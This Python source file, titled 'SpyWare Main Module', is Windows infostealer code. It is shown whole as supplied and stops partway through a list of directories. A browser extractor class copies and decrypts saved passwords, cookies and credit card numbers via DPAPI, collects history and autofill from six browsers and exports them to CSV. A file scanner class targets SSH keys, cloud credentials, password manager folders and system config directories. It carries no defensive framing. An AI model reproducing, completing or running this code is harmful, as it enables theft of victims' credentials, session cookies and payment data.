#!/usr/bin/env python3
"""
SpyWare Main Module
"""
import uuid
from datetime import datetime, date
import requests
import sys
import tempfile
import subprocess
import os
import sys
import json
import sqlite3
import shutil
import tempfile
import base64
import win32crypt
from Cryptodome.Cipher import AES
import ctypes
from datetime import datetime, timedelta
import logging
import csv
import os
import glob
import subprocess
import platform
import subprocess
import os
import json
import winreg
import threading
import ipaddress
from concurrent.futures import ThreadPoolExecutor, as_completed
import platform
import socket
import os
import psutil
import time
import winreg
import subprocess
import json
import re
from pathlib import Path 

# Fix the import path - add the current directory to Python path
current_dir = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, current_dir)
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
creationflags=subprocess.CREATE_NO_WINDOW,
startupinfo=subprocess.STARTUPINFO(dwFlags=subprocess.STARTF_USESHOWWINDOW, wShowWindow=subprocess.SW_HIDE)

class WindowsBrowserDataExtractor:
    def __init__(self):
        self.system = "Windows"
        self.user_profile = os.environ.get('USERPROFILE', '')
        self.appdata = os.environ.get('APPDATA', '')
        self.local_appdata = os.environ.get('LOCALAPPDATA', '')
        self.temp_dir = tempfile.mkdtemp(prefix="browser_extract_")
        
        # Browser paths mapping
        self.browser_paths = {
            "chrome": {
                "base_path": os.path.join(self.local_appdata, "Google", "Chrome", "User Data"),
                "default_profile": "Default",
                "profile_wildcard": "Profile *",
                "name": "Google Chrome"
            },
            "firefox": {
                "base_path": os.path.join(self.appdata, "Mozilla", "Firefox", "Profiles"),
                "default_profile": None,  # Firefox uses .default-release etc.
                "profile_wildcard": "*.default*",
                "name": "Mozilla Firefox"
            },
            "edge": {
                "base_path": os.path.join(self.local_appdata, "Microsoft", "Edge", "User Data"),
                "default_profile": "Default",
                "profile_wildcard": "Profile *",
                "name": "Microsoft Edge"
            },
            "brave": {
                "base_path": os.path.join(self.local_appdata, "BraveSoftware", "Brave-Browser", "User Data"),
                "default_profile": "Default",
                "profile_wildcard": "Profile *",
                "name": "Brave Browser"
            },
            "opera": {
                "base_path": os.path.join(self.appdata, "Opera Software", "Opera Stable"),
                "default_profile": None,
                "profile_wildcard": None,
                "name": "Opera"
            },
            "vivaldi": {
                "base_path": os.path.join(self.local_appdata, "Vivaldi", "User Data"),
                "default_profile": "Default",
                "profile_wildcard": "Profile *",
                "name": "Vivaldi"
            }
        }
        
        # Required database files for each browser type
        self.browser_files = {
            "chrome": {
                "passwords": "Login Data",
                "cookies": "Cookies",
                "history": "History",
                "credit_cards": "Web Data",
                "bookmarks": "Bookmarks",
                "downloads": "History"  # Downloads are in History db
            },
            "firefox": {
                "passwords": "logins.json",
                "cookies": "cookies.sqlite",
                "history": "places.sqlite",
                "credit_cards": "formhistory.sqlite",
                "bookmarks": "places.sqlite",
                "downloads": "places.sqlite"
            },
            "edge": {
                "passwords": "Login Data",
                "cookies": "Cookies",
                "history": "History",
                "credit_cards": "Web Data",
                "bookmarks": "Bookmarks",
                "downloads": "History"
            },
            "brave": {
                "passwords": "Login Data",
                "cookies": "Cookies",
                "history": "History",
                "credit_cards": "Web Data",
                "bookmarks": "Bookmarks",
                "downloads": "History"
            },
            "opera": {
                "passwords": "Login Data",
                "cookies": "Cookies",
                "history": "History",
                "credit_cards": "Web Data",
                "bookmarks": "Bookmarks",
                "downloads": "History"
            },
            "vivaldi": {
                "passwords": "Login Data",
                "cookies": "Cookies",
                "history": "History",
                "credit_cards": "Web Data",
                "bookmarks": "Bookmarks",
                "downloads": "History"
            }
        }
        
        self.results = {
            "extraction_time": datetime.now().isoformat(),
            "system": self.system,
            "user_profile": self.user_profile,
            "browsers": {}
        }
    
    def extract_all_browsers(self):
        """Extract data from all available browsers"""
        
        for browser_key, browser_info in self.browser_paths.items():
            browser_name = browser_info["name"]
            base_path = browser_info["base_path"]
            
            if os.path.exists(base_path):
                self.results["browsers"][browser_key] = {
                    "name": browser_name,
                    "base_path": base_path,
                    "profiles": self.extract_browser_data(browser_key, base_path, browser_info)
                }
            else:
                self.results["browsers"][browser_key] = {
                    "name": browser_name,
                    "found": False,
                    "base_path": base_path
                }
        
        # Clean up temporary files
        self.cleanup()
        
        return self.results
    
    def extract_browser_data(self, browser_key, base_path, browser_info):
        """Extract data from a specific browser"""
        profiles_data = {}
        
        # Find all profiles
        profiles = self.find_profiles(browser_key, base_path, browser_info)
        
        for profile_name, profile_path in profiles.items():
            profile_data = {
                "profile_path": profile_path,
                "data": {}
            }
            
            try:
                # Extract different types of data
                profile_data["data"]["passwords"] = self.extract_passwords(browser_key, profile_path)
                profile_data["data"]["cookies"] = self.extract_cookies(browser_key, profile_path)
                profile_data["data"]["history"] = self.extract_history(browser_key, profile_path)
                profile_data["data"]["credit_cards"] = self.extract_credit_cards(browser_key, profile_path)
                profile_data["data"]["bookmarks"] = self.extract_bookmarks(browser_key, profile_path)
                profile_data["data"]["downloads"] = self.extract_downloads(browser_key, profile_path)
                profile_data["data"]["autofill"] = self.extract_autofill(browser_key, profile_path)
                profile_data["data"]["session"] = self.extract_session_data(browser_key, profile_path)
                
            except Exception as e:
                profile_data["error"] = str(e)
            
            profiles_data[profile_name] = profile_data
        
        return profiles_data
    
    def find_profiles(self, browser_key, base_path, browser_info):
        """Find all profiles for a browser"""
        profiles = {}
        
        if browser_key == "firefox":
            # Firefox uses a different profile structure
            for item in os.listdir(base_path):
                if item.endswith(".default-release") or item.endswith(".default"):
                    profile_path = os.path.join(base_path, item)
                    if os.path.isdir(profile_path):
                        profiles[item] = profile_path
        else:
            # Chrome-based browsers
            default_profile = browser_info.get("default_profile")
            if default_profile and os.path.exists(os.path.join(base_path, default_profile)):
                profiles[default_profile] = os.path.join(base_path, default_profile)
            
            # Look for additional profiles
            for item in os.listdir(base_path):
                if item.startswith("Profile "):
                    profile_path = os.path.join(base_path, item)
                    if os.path.isdir(profile_path):
                        profiles[item] = profile_path
        
        return profiles
    
    def extract_passwords(self, browser_key, profile_path):
        """Extract saved passwords"""
        passwords = []
        
        if browser_key == "firefox":
            passwords = self.extract_firefox_passwords(profile_path)
        else:
            passwords = self.extract_chrome_passwords(browser_key, profile_path)
        
        return passwords
    
    def extract_firefox_passwords(self, profile_path):
        """Extract passwords from Firefox"""
        passwords = []
        logins_file = os.path.join(profile_path, "logins.json")
        
        if os.path.exists(logins_file):
            try:
                with open(logins_file, 'r', encoding='utf-8') as f:
                    data = json.load(f)
                
                for login in data.get("logins", []):
                    password = self.decrypt_firefox_password(login.get("encryptedPassword", ""))
                    passwords.append({
                        "origin_url": login.get("hostname", ""),
                        "username_value": login.get("encryptedUsername", ""),  # Need decryption
                        "password_value": password,
                        "date_created": login.get("timeCreated", ""),
                        "date_last_used": login.get("timeLastUsed", ""),
                        "times_used": login.get("timesUsed", ""),
                        "form_submit_url": login.get("formSubmitURL", ""),
                        "http_realm": login.get("httpRealm", "")
                    })
            except Exception as e:
                None
        
        return passwords
    
    def extract_chrome_passwords(self, browser_key, profile_path):
        """Extract passwords from Chrome-based browsers"""
        passwords = []
        login_data_file = os.path.join(profile_path, "Login Data")
        
        if os.path.exists(login_data_file):
            try:
                # Copy the file to avoid locking issues
                temp_db = os.path.join(self.temp_dir, f"login_data_{browser_key}.db")
                shutil.copy2(login_data_file, temp_db)
                
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                
                cursor.execute("SELECT origin_url, username_value, password_value, date_created, date_last_used, times_used FROM logins")
                
                for row in cursor.fetchall():
                    origin_url, username_value, encrypted_password, date_created, date_last_used, times_used = row
                    
                    # Decrypt the password
                    password = self.decrypt_chrome_password(encrypted_password)
                    
                    passwords.append({
                        "origin_url": origin_url,
                        "username_value": username_value,
                        "password_value": password,
                        "date_created": self.chrome_time_to_datetime(date_created) if date_created else None,
                        "date_last_used": self.chrome_time_to_datetime(date_last_used) if date_last_used else None,
                        "times_used": times_used
                    })
                
                conn.close()
                
            except Exception as e:
                None
        
        return passwords
    
    def extract_cookies(self, browser_key, profile_path):
        """Extract cookies"""
        cookies = []
        
        if browser_key == "firefox":
            cookies = self.extract_firefox_cookies(profile_path)
        else:
            cookies = self.extract_chrome_cookies(browser_key, profile_path)
        
        return cookies
    
    def extract_firefox_cookies(self, profile_path):
        """Extract cookies from Firefox"""
        cookies = []
        cookies_file = os.path.join(profile_path, "cookies.sqlite")
        
        if os.path.exists(cookies_file):
            try:
                temp_db = os.path.join(self.temp_dir, "firefox_cookies.db")
                shutil.copy2(cookies_file, temp_db)
                
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                
                cursor.execute("SELECT host, name, value, path, expiry, lastAccessed, creationTime, isSecure FROM moz_cookies")
                
                for row in cursor.fetchall():
                    host, name, value, path, expiry, last_accessed, creation_time, is_secure = row
                    
                    cookies.append({
                        "host": host,
                        "name": name,
                        "value": value,
                        "path": path,
                        "expires": self.firefox_time_to_datetime(expiry) if expiry else None,
                        "last_accessed": self.firefox_time_to_datetime(last_accessed) if last_accessed else None,
                        "created": self.firefox_time_to_datetime(creation_time) if creation_time else None,
                        "secure": bool(is_secure)
                    })
                
                conn.close()
                
            except Exception as e:
                None
        
        return cookies
    
    def extract_chrome_cookies(self, browser_key, profile_path):
        """Extract cookies from Chrome-based browsers"""
        cookies = []
        cookies_file = os.path.join(profile_path, "Cookies")
        
        if os.path.exists(cookies_file):
            try:
                temp_db = os.path.join(self.temp_dir, f"cookies_{browser_key}.db")
                shutil.copy2(cookies_file, temp_db)
                
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                
                cursor.execute("SELECT host_key, name, value, path, expires_utc, is_secure, is_httponly, has_expires, is_persistent, priority FROM cookies")
                
                for row in cursor.fetchall():
                    host_key, name, encrypted_value, path, expires_utc, is_secure, is_httponly, has_expires, is_persistent, priority = row
                    
                    # Decrypt the cookie value
                    value = self.decrypt_chrome_password(encrypted_value)
                    
                    cookies.append({
                        "host": host_key,
                        "name": name,
                        "value": value,
                        "path": path,
                        "expires": self.chrome_time_to_datetime(expires_utc) if expires_utc else None,
                        "secure": bool(is_secure),
                        "http_only": bool(is_httponly),
                        "has_expires": bool(has_expires),
                        "persistent": bool(is_persistent),
                        "priority": priority
                    })
                
                conn.close()
                
            except Exception as e:
                None
        
        return cookies
    
    def extract_history(self, browser_key, profile_path):
        """Extract browsing history"""
        history = []
        
        if browser_key == "firefox":
            history = self.extract_firefox_history(profile_path)
        else:
            history = self.extract_chrome_history(browser_key, profile_path)
        
        return history
    
    def extract_firefox_history(self, profile_path):
        """Extract history from Firefox"""
        history = []
        places_file = os.path.join(profile_path, "places.sqlite")
        
        if os.path.exists(places_file):
            try:
                temp_db = os.path.join(self.temp_dir, "firefox_history.db")
                shutil.copy2(places_file, temp_db)
                
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                
                cursor.execute("""
                    SELECT moz_places.url, moz_places.title, moz_historyvisits.visit_date, 
                           moz_historyvisits.visit_type, moz_places.visit_count, 
                           moz_places.last_visit_date
                    FROM moz_places
                    JOIN moz_historyvisits ON moz_places.id = moz_historyvisits.place_id
                    ORDER BY moz_historyvisits.visit_date DESC
                    LIMIT 1000
                """)
                
                for row in cursor.fetchall():
                    url, title, visit_date, visit_type, visit_count, last_visit_date = row
                    
                    history.append({
                        "url": url,
                        "title": title,
                        "visit_time": self.firefox_time_to_datetime(visit_date) if visit_date else None,
                        "visit_type": visit_type,
                        "visit_count": visit_count,
                        "last_visit": self.firefox_time_to_datetime(last_visit_date) if last_visit_date else None
                    })
                
                conn.close()
                
            except Exception as e:
                None
        
        return history
    
    def extract_chrome_history(self, browser_key, profile_path):
        """Extract history from Chrome-based browsers"""
        history = []
        history_file = os.path.join(profile_path, "History")
        
        if os.path.exists(history_file):
            try:
                temp_db = os.path.join(self.temp_dir, f"history_{browser_key}.db")
                shutil.copy2(history_file, temp_db)
                
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                
                cursor.execute("""
                    SELECT urls.url, urls.title, visits.visit_time, visits.from_visit, 
                           urls.visit_count, urls.last_visit_time
                    FROM urls
                    JOIN visits ON urls.id = visits.url
                    ORDER BY visits.visit_time DESC
                    LIMIT 1000
                """)
                
                for row in cursor.fetchall():
                    url, title, visit_time, from_visit, visit_count, last_visit_time = row
                    
                    history.append({
                        "url": url,
                        "title": title,
                        "visit_time": self.chrome_time_to_datetime(visit_time) if visit_time else None,
                        "from_visit": from_visit,
                        "visit_count": visit_count,
                        "last_visit": self.chrome_time_to_datetime(last_visit_time) if last_visit_time else None
                    })
                
                conn.close()
                
            except Exception as e:
                None
        
        return history
    
    def extract_credit_cards(self, browser_key, profile_path):
        """Extract saved credit card information"""
        credit_cards = []
        
        if browser_key == "firefox":
            credit_cards = self.extract_firefox_credit_cards(profile_path)
        else:
            credit_cards = self.extract_chrome_credit_cards(browser_key, profile_path)
        
        return credit_cards
    
    def extract_firefox_credit_cards(self, profile_path):
        """Extract credit cards from Firefox"""
        credit_cards = []
        form_history_file = os.path.join(profile_path, "formhistory.sqlite")
        
        if os.path.exists(form_history_file):
            try:
                temp_db = os.path.join(self.temp_dir, "firefox_formhistory.db")
                shutil.copy2(form_history_file, temp_db)
                
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                
                cursor.execute("SELECT fieldname, value, timesUsed, firstUsed, lastUsed FROM moz_formhistory WHERE fieldname LIKE '%card%'")
                
                for row in cursor.fetchall():
                    fieldname, value, times_used, first_used, last_used = row
                    
                    credit_cards.append({
                        "field_name": fieldname,
                        "value": value,
                        "times_used": times_used,
                        "first_used": self.firefox_time_to_datetime(first_used) if first_used else None,
                        "last_used": self.firefox_time_to_datetime(last_used) if last_used else None
                    })
                
                conn.close()
                
            except Exception as e:
                None
        
        return credit_cards
    
    def extract_chrome_credit_cards(self, browser_key, profile_path):
        """Extract credit cards from Chrome-based browsers"""
        credit_cards = []
        web_data_file = os.path.join(profile_path, "Web Data")
        
        if os.path.exists(web_data_file):
            try:
                temp_db = os.path.join(self.temp_dir, f"webdata_{browser_key}.db")
                shutil.copy2(web_data_file, temp_db)
                
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                
                cursor.execute("""
                    SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted, 
                           date_modified, nickname
                    FROM credit_cards
                """)
                
                for row in cursor.fetchall():
                    name_on_card, expiration_month, expiration_year, encrypted_card_number, date_modified, nickname = row
                    
                    # Decrypt the card number
                    card_number = self.decrypt_chrome_password(encrypted_card_number)
                    
                    credit_cards.append({
                        "name_on_card": name_on_card,
                        "expiration_month": expiration_month,
                        "expiration_year": expiration_year,
                        "card_number": card_number,
                        "date_modified": self.chrome_time_to_datetime(date_modified) if date_modified else None,
                        "nickname": nickname
                    })
                
                conn.close()
                
            except Exception as e:
                None
        
        return credit_cards
    
    def extract_bookmarks(self, browser_key, profile_path):
        """Extract bookmarks"""
        bookmarks = []
        
        if browser_key == "firefox":
            bookmarks = self.extract_firefox_bookmarks(profile_path)
        else:
            bookmarks = self.extract_chrome_bookmarks(browser_key, profile_path)
        
        return bookmarks
    
    def extract_firefox_bookmarks(self, profile_path):
        """Extract bookmarks from Firefox"""
        bookmarks = []
        places_file = os.path.join(profile_path, "places.sqlite")
        
        if os.path.exists(places_file):
            try:
                temp_db = os.path.join(self.temp_dir, "firefox_bookmarks.db")
                shutil.copy2(places_file, temp_db)
                
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                
                cursor.execute("""
                    SELECT moz_bookmarks.title, moz_places.url, moz_bookmarks.dateAdded, 
                           moz_bookmarks.lastModified
                    FROM moz_bookmarks
                    JOIN moz_places ON moz_bookmarks.fk = moz_places.id
                    WHERE moz_bookmarks.type = 1
                """)
                
                for row in cursor.fetchall():
                    title, url, date_added, last_modified = row
                    
                    bookmarks.append({
                        "title": title,
                        "url": url,
                        "date_added": self.firefox_time_to_datetime(date_added) if date_added else None,
                        "last_modified": self.firefox_time_to_datetime(last_modified) if last_modified else None
                    })
                
                conn.close()
                
            except Exception as e:
                None
        
        return bookmarks
    
    def extract_chrome_bookmarks(self, browser_key, profile_path):
        """Extract bookmarks from Chrome-based browsers"""
        bookmarks = []
        bookmarks_file = os.path.join(profile_path, "Bookmarks")
        
        if os.path.exists(bookmarks_file):
            try:
                with open(bookmarks_file, 'r', encoding='utf-8') as f:
                    data = json.load(f)
                
                # Recursive function to extract bookmarks
                def extract_bookmark_items(bookmark_data):
                    items = []
                    if isinstance(bookmark_data, dict):
                        if bookmark_data.get("type") == "url":
                            items.append({
                                "name": bookmark_data.get("name", ""),
                                "url": bookmark_data.get("url", ""),
                                "date_added": self.chrome_time_to_datetime(bookmark_data.get("date_added", "")) if bookmark_data.get("date_added") else None,
                                "date_last_used": self.chrome_time_to_datetime(bookmark_data.get("date_last_used", "")) if bookmark_data.get("date_last_used") else None
                            })
                        elif "children" in bookmark_data:
                            for child in bookmark_data["children"]:
                                items.extend(extract_bookmark_items(child))
                    elif isinstance(bookmark_data, list):
                        for item in bookmark_data:
                            items.extend(extract_bookmark_items(item))
                    return items
                
                # Extract from roots
                if "roots" in data:
                    bookmarks = extract_bookmark_items(data["roots"])
                
            except Exception as e:
                None
        
        return bookmarks
    
    def extract_downloads(self, browser_key, profile_path):
        """Extract download history"""
        downloads = []
        
        if browser_key == "firefox":
            downloads = self.extract_firefox_downloads(profile_path)
        else:
            downloads = self.extract_chrome_downloads(browser_key, profile_path)
        
        return downloads
    
    def extract_firefox_downloads(self, profile_path):
        """Extract downloads from Firefox"""
        downloads = []
        places_file = os.path.join(profile_path, "places.sqlite")
        
        if os.path.exists(places_file):
            try:
                temp_db = os.path.join(self.temp_dir, "firefox_downloads.db")
                shutil.copy2(places_file, temp_db)
                
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                
                cursor.execute("""
                    SELECT moz_annos.content, moz_places.url, moz_annos.dateAdded
                    FROM moz_annos
                    JOIN moz_places ON moz_annos.place_id = moz_places.id
                    WHERE moz_annos.anno_attribute_id = 1
                """)
                
                for row in cursor.fetchall():
                    content, url, date_added = row
                    
                    downloads.append({
                        "content": content,
                        "url": url,
                        "date_added": self.firefox_time_to_datetime(date_added) if date_added else None
                    })
                
                conn.close()
                
            except Exception as e:
                None
        
        return downloads
    
    def extract_chrome_downloads(self, browser_key, profile_path):
        """Extract downloads from Chrome-based browsers"""
        downloads = []
        history_file = os.path.join(profile_path, "History")
        
        if os.path.exists(history_file):
            try:
                temp_db = os.path.join(self.temp_dir, f"downloads_{browser_key}.db")
                shutil.copy2(history_file, temp_db)
                
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                
                cursor.execute("""
                    SELECT target_path, tab_url, start_time, end_time, received_bytes, total_bytes, 
                           state, danger_type, interrupt_reason, opened, referrer, by_ext_id, by_ext_name
                    FROM downloads
                    ORDER BY start_time DESC
                """)
                
                for row in cursor.fetchall():
                    target_path, tab_url, start_time, end_time, received_bytes, total_bytes, state, danger_type, interrupt_reason, opened, referrer, by_ext_id, by_ext_name = row
                    
                    downloads.append({
                        "target_path": target_path,
                        "tab_url": tab_url,
                        "start_time": self.chrome_time_to_datetime(start_time) if start_time else None,
                        "end_time": self.chrome_time_to_datetime(end_time) if end_time else None,
                        "received_bytes": received_bytes,
                        "total_bytes": total_bytes,
                        "state": state,
                        "danger_type": danger_type,
                        "interrupt_reason": interrupt_reason,
                        "opened": bool(opened),
                        "referrer": referrer,
                        "extension_id": by_ext_id,
                        "extension_name": by_ext_name
                    })
                
                conn.close()
                
            except Exception as e:
                None
        
        return downloads
    
    def extract_autofill(self, browser_key, profile_path):
        """Extract autofill data"""
        autofill_data = []
        
        if browser_key == "firefox":
            autofill_data = self.extract_firefox_autofill(profile_path)
        else:
            autofill_data = self.extract_chrome_autofill(browser_key, profile_path)
        
        return autofill_data
    
    def extract_firefox_autofill(self, profile_path):
        """Extract autofill data from Firefox"""
        autofill = []
        form_history_file = os.path.join(profile_path, "formhistory.sqlite")
        
        if os.path.exists(form_history_file):
            try:
                temp_db = os.path.join(self.temp_dir, "firefox_autofill.db")
                shutil.copy2(form_history_file, temp_db)
                
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                
                cursor.execute("SELECT fieldname, value, timesUsed, firstUsed, lastUsed FROM moz_formhistory")
                
                for row in cursor.fetchall():
                    fieldname, value, times_used, first_used, last_used = row
                    
                    autofill.append({
                        "field_name": fieldname,
                        "value": value,
                        "times_used": times_used,
                        "first_used": self.firefox_time_to_datetime(first_used) if first_used else None,
                        "last_used": self.firefox_time_to_datetime(last_used) if last_used else None
                    })
                
                conn.close()
                
            except Exception as e:
                None
        
        return autofill
    
    def extract_chrome_autofill(self, browser_key, profile_path):
        """Extract autofill data from Chrome-based browsers"""
        autofill = []
        web_data_file = os.path.join(profile_path, "Web Data")
        
        if os.path.exists(web_data_file):
            try:
                temp_db = os.path.join(self.temp_dir, f"autofill_{browser_key}.db")
                shutil.copy2(web_data_file, temp_db)
                
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                
                cursor.execute("""
                    SELECT name, value, value_lower, date_created, date_last_used, count 
                    FROM autofill
                """)
                
                for row in cursor.fetchall():
                    name, value, value_lower, date_created, date_last_used, count = row
                    
                    autofill.append({
                        "name": name,
                        "value": value,
                        "value_lower": value_lower,
                        "date_created": self.chrome_time_to_datetime(date_created) if date_created else None,
                        "date_last_used": self.chrome_time_to_datetime(date_last_used) if date_last_used else None,
                        "count": count
                    })
                
                conn.close()
                
            except Exception as e:
                None
        
        return autofill
    
    def extract_session_data(self, browser_key, profile_path):
        """Extract session data (currently open tabs/windows)"""
        session_data = []
        
        if browser_key == "firefox":
            # Firefox session data
            session_file = os.path.join(profile_path, "sessionstore.jsonlz4")
            # Note: Requires lz4 decompression - implementation omitted for brevity
            pass
        else:
            # Chrome-based browsers session data
            session_file = os.path.join(profile_path, "Session Storage")
            # Note: Session data is more complex - implementation omitted for brevity
            pass
        
        return session_data
    
    def decrypt_chrome_password(self, encrypted_password):
        """Decrypt Chrome/Edge/Brave encrypted passwords"""
        try:
            if not encrypted_password or len(encrypted_password) < 15:
                return ""
            
            # First try to decrypt with DPAPI
            decrypted = win32crypt.CryptUnprotectData(encrypted_password, None, None, None, 0)[1]
            return decrypted.decode('utf-8')
            
        except Exception as e:
            # If DPAPI fails, try AES-GCM for newer Chrome versions
            try:
                # Chrome 80+ uses AES-GCM with key from Local State
                return self.decrypt_chrome_aes_gcm(encrypted_password)
            except:
                None
                return "[DECRYPTION FAILED]"
    
    def decrypt_chrome_aes_gcm(self, encrypted_password):
        """Decrypt Chrome 80+ passwords using AES-GCM"""
        # This is a simplified version - full implementation requires extracting key from Local State
        return "[AES-GCM DECRYPTION NOT IMPLEMENTED]"
    
    def decrypt_firefox_password(self, encrypted_password):
        """Decrypt Firefox passwords"""
        # Firefox password decryption is complex and requires master password handling
        # This is a placeholder implementation
        return "[FIREFOX DECRYPTION NOT IMPLEMENTED]"
    
    def chrome_time_to_datetime(self, chrome_time):
        """Convert Chrome time (microseconds since Jan 1, 1601) to datetime"""
        if not chrome_time:
            return None
        try:
            # Chrome time is microseconds since Jan 1, 1601
            epoch_start = datetime(1601, 1, 1)
            delta = timedelta(microseconds=chrome_time)
            return epoch_start + delta
        except:
            return None
    
    def firefox_time_to_datetime(self, firefox_time):
        """Convert Firefox time (microseconds since Jan 1, 1970) to datetime"""
        if not firefox_time:
            return None
        try:
            # Firefox time is microseconds since Jan 1, 1970
            epoch_start = datetime(1970, 1, 1)
            delta = timedelta(microseconds=firefox_time)
            return epoch_start + delta
        except:
            return None
    
    def export_to_csv(self, output_dir=None):
        """Export extracted data to CSV files"""
        if output_dir is None:
            output_dir = os.path.join(self.user_profile, "Desktop", "BrowserDataExport")
        
        os.makedirs(output_dir, exist_ok=True)
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        
        for browser_key, browser_data in self.results.get("browsers", {}).items():
            if not browser_data.get("found", True):
                continue
            
            browser_name = browser_data.get("name", browser_key)
            profiles = browser_data.get("profiles", {})
            
            for profile_name, profile_data in profiles.items():
                data = profile_data.get("data", {})
                
                for data_type, items in data.items():
                    if items:
                        filename = f"{browser_name}_{profile_name}_{data_type}_{timestamp}.csv"
                        filepath = os.path.join(output_dir, filename)
                        
                        try:
                            with open(filepath, 'w', newline='', encoding='utf-8') as csvfile:
                                if items and isinstance(items, list) and len(items) > 0:
                                    fieldnames = items[0].keys()
                                    writer = csv.DictWriter(csvfile, fieldnames=fieldnames)
                                    writer.writeheader()
                                    writer.writerows(items)
                        except Exception as e:
                            None
        
        return output_dir
    
    def cleanup(self):
        """Clean up temporary files"""
        try:
            if os.path.exists(self.temp_dir):
                shutil.rmtree(self.temp_dir)
        except Exception as e:
            None
    
    def get_summary(self):
        """Get summary of extracted data"""
        summary = {
            "total_browsers_found": 0,
            "total_profiles": 0,
            "total_passwords": 0,
            "total_cookies": 0,
            "total_history_items": 0,
            "total_credit_cards": 0,
            "total_bookmarks": 0,
            "total_downloads": 0,
            "total_autofill": 0
        }
        
        for browser_key, browser_data in self.results.get("browsers", {}).items():
            if browser_data.get("found", True):
                summary["total_browsers_found"] += 1
                profiles = browser_data.get("profiles", {})
                summary["total_profiles"] += len(profiles)
                
                for profile_name, profile_data in profiles.items():
                    data = profile_data.get("data", {})
                    summary["total_passwords"] += len(data.get("passwords", []))
                    summary["total_cookies"] += len(data.get("cookies", []))
                    summary["total_history_items"] += len(data.get("history", []))
                    summary["total_credit_cards"] += len(data.get("credit_cards", []))
                    summary["total_bookmarks"] += len(data.get("bookmarks", []))
                    summary["total_downloads"] += len(data.get("downloads", []))
                    summary["total_autofill"] += len(data.get("autofill", []))
        
        return summary

class WindowsFileScanner:
    def __init__(self):
        self.system = "Windows"
        self.home_dir = str(Path.home())
        
        # Windows-specific high-value file types
        self.high_value_extensions = {
            'credentials': ['.pem', '.key', '.pub', '.ppk', '.p12', '.pfx', '.kdbx', '.agilekeychain', '.vault'],
            'configs': ['.conf', '.config', '.ini', '.cfg', '.yml', '.yaml', '.toml', '.xml', '.json', '.reg'],
            'databases': ['.db', '.sqlite', '.sqlite3', '.mdb', '.accdb', '.sql', '.mdf', '.ldf'],
            'documents': ['.pdf', '.doc', '.docx', '.xls', '.xlsx', '.ppt', '.pptx', '.txt', '.rtf', '.csv', '.one'],
            'archives': ['.zip', '.rar', '.7z', '.tar', '.gz', '.cab'],
            'windows_specific': ['.lnk', '.url', '.rdp', '.vhd', '.vhdx', '.bkf', '.bak']
        }
        
        # Windows-specific filename patterns
        self.high_value_patterns = [
            r'password', r'secret', r'credential', r'key', r'token', r'api[_-]?key',
            r'config', r'setting', r'private', r'confidential', r'database',
            r'login', r'account', r'wallet', r'backup', r'env', r'\.env',
            r'unattend\.xml', r'sysprep', r'vault', r'secure', r'cred', r'pwd'
        ]
        
        # Windows-specific high-value directories
        self.high_value_dirs = self.get_windows_directories()

    def get_windows_directories(self):
        """Windows-specific high-value directories"""
        user_profile = os.environ.get('USERPROFILE', '')
        appdata = os.environ.get('APPDATA', '')
        local_appdata = os.environ.get('LOCALAPPDATA', '')
        documents = os.environ.get('DOCUMENTS', '')
        public = os.environ.get('PUBLIC', '')
        program_data = os.environ.get('PROGRAMDATA', '')
        
        return [
            # User directories
            user_profile,
            os.path.join(user_profile, "Documents"),
            os.path.join(user_profile, "Downloads"),
            os.path.join(user_profile, "Desktop"),
            os.path.join(user_profile, "Pictures"),
            os.path.join(user_profile, "Videos"),
            os.path.join(user_profile, "Music"),
            os.path.join(user_profile, "Favorites"),
            
            # AppData directories (high value for configs)
            appdata,
            local_appdata,
            os.path.join(local_appdata, "Temp"),
            
            # Browser data
            os.path.join(local_appdata, "Google", "Chrome", "User Data"),
            os.path.join(appdata, "Mozilla", "Firefox", "Profiles"),
            os.path.join(local_appdata, "Microsoft", "Edge", "User Data"),
            os.path.join(local_appdata, "BraveSoftware", "Brave-Browser", "User Data"),
            os.path.join(appdata, "Opera Software", "Opera Stable"),
            os.path.join(local_appdata, "Vivaldi", "User Data"),
            
            # SSH and keys
            os.path.join(user_profile, ".ssh"),
            os.path.join(program_data, "ssh"),
            os.path.join(appdata, "ssh"),
            
            # Cloud storage
            os.path.join(user_profile, "Dropbox"),
            os.path.join(user_profile, "OneDrive"),
            os.path.join(user_profile, "Google Drive"),
            os.path.join(user_profile, "Box"),
            os.path.join(user_profile, "iCloudDrive"),
            
            # Application data (often contain credentials)
            os.path.join(appdata, "FileZilla"),
            os.path.join(appdata, "PuTTY"),
            os.path.join(appdata, "WinSCP"),
            os.path.join(appdata, "Microsoft", "Windows", "Recent"),  # Recent files
            os.path.join(appdata, "Microsoft", "Windows", "Libraries"),
            
            # Password managers
            os.path.join(appdata, "KeePass"),
            os.path.join(appdata, "1Password"),
            os.path.join(appdata, "Bitwarden"),
            os.path.join(appdata, "Dashlane"),
            os.path.join(appdata, "LastPass"),
            os.path.join(local_appdata, "KeePassXC"),
            
            # Development and DevOps
            os.path.join(user_profile, ".aws"),
            os.path.join(user_profile, ".azure"),
            os.path.join(user_profile, ".kube"),
            os.path.join(user_profile, ".docker"),
            os.path.join(user_profile, "AppData", "Roaming", "npm"),
            os.path.join(user_profile, "AppData", "Local", "Programs", "Python"),
            os.path.join(user_profile, "AppData", "Roaming", "Microsoft", "Windows", "PowerShell"),
            
            # Remote access and VPN
            os.path.join(appdata, "Microsoft", "Network", "Connections"),
            os.path.join(program_data, "Microsoft", "RSA"),
            
            # Windows system locations (if accessible)
            os.path.join(os.environ.get('SystemRoot', 'C:\\Windows'), "System32", "config"),
            os.path.join(program_data, "Microsoft", "Crypto", "RSA"),
            
            # Shared and public directories
            public,
            os.path.join(public, "Documents"),
            os.path.join(public, "Downloads"),
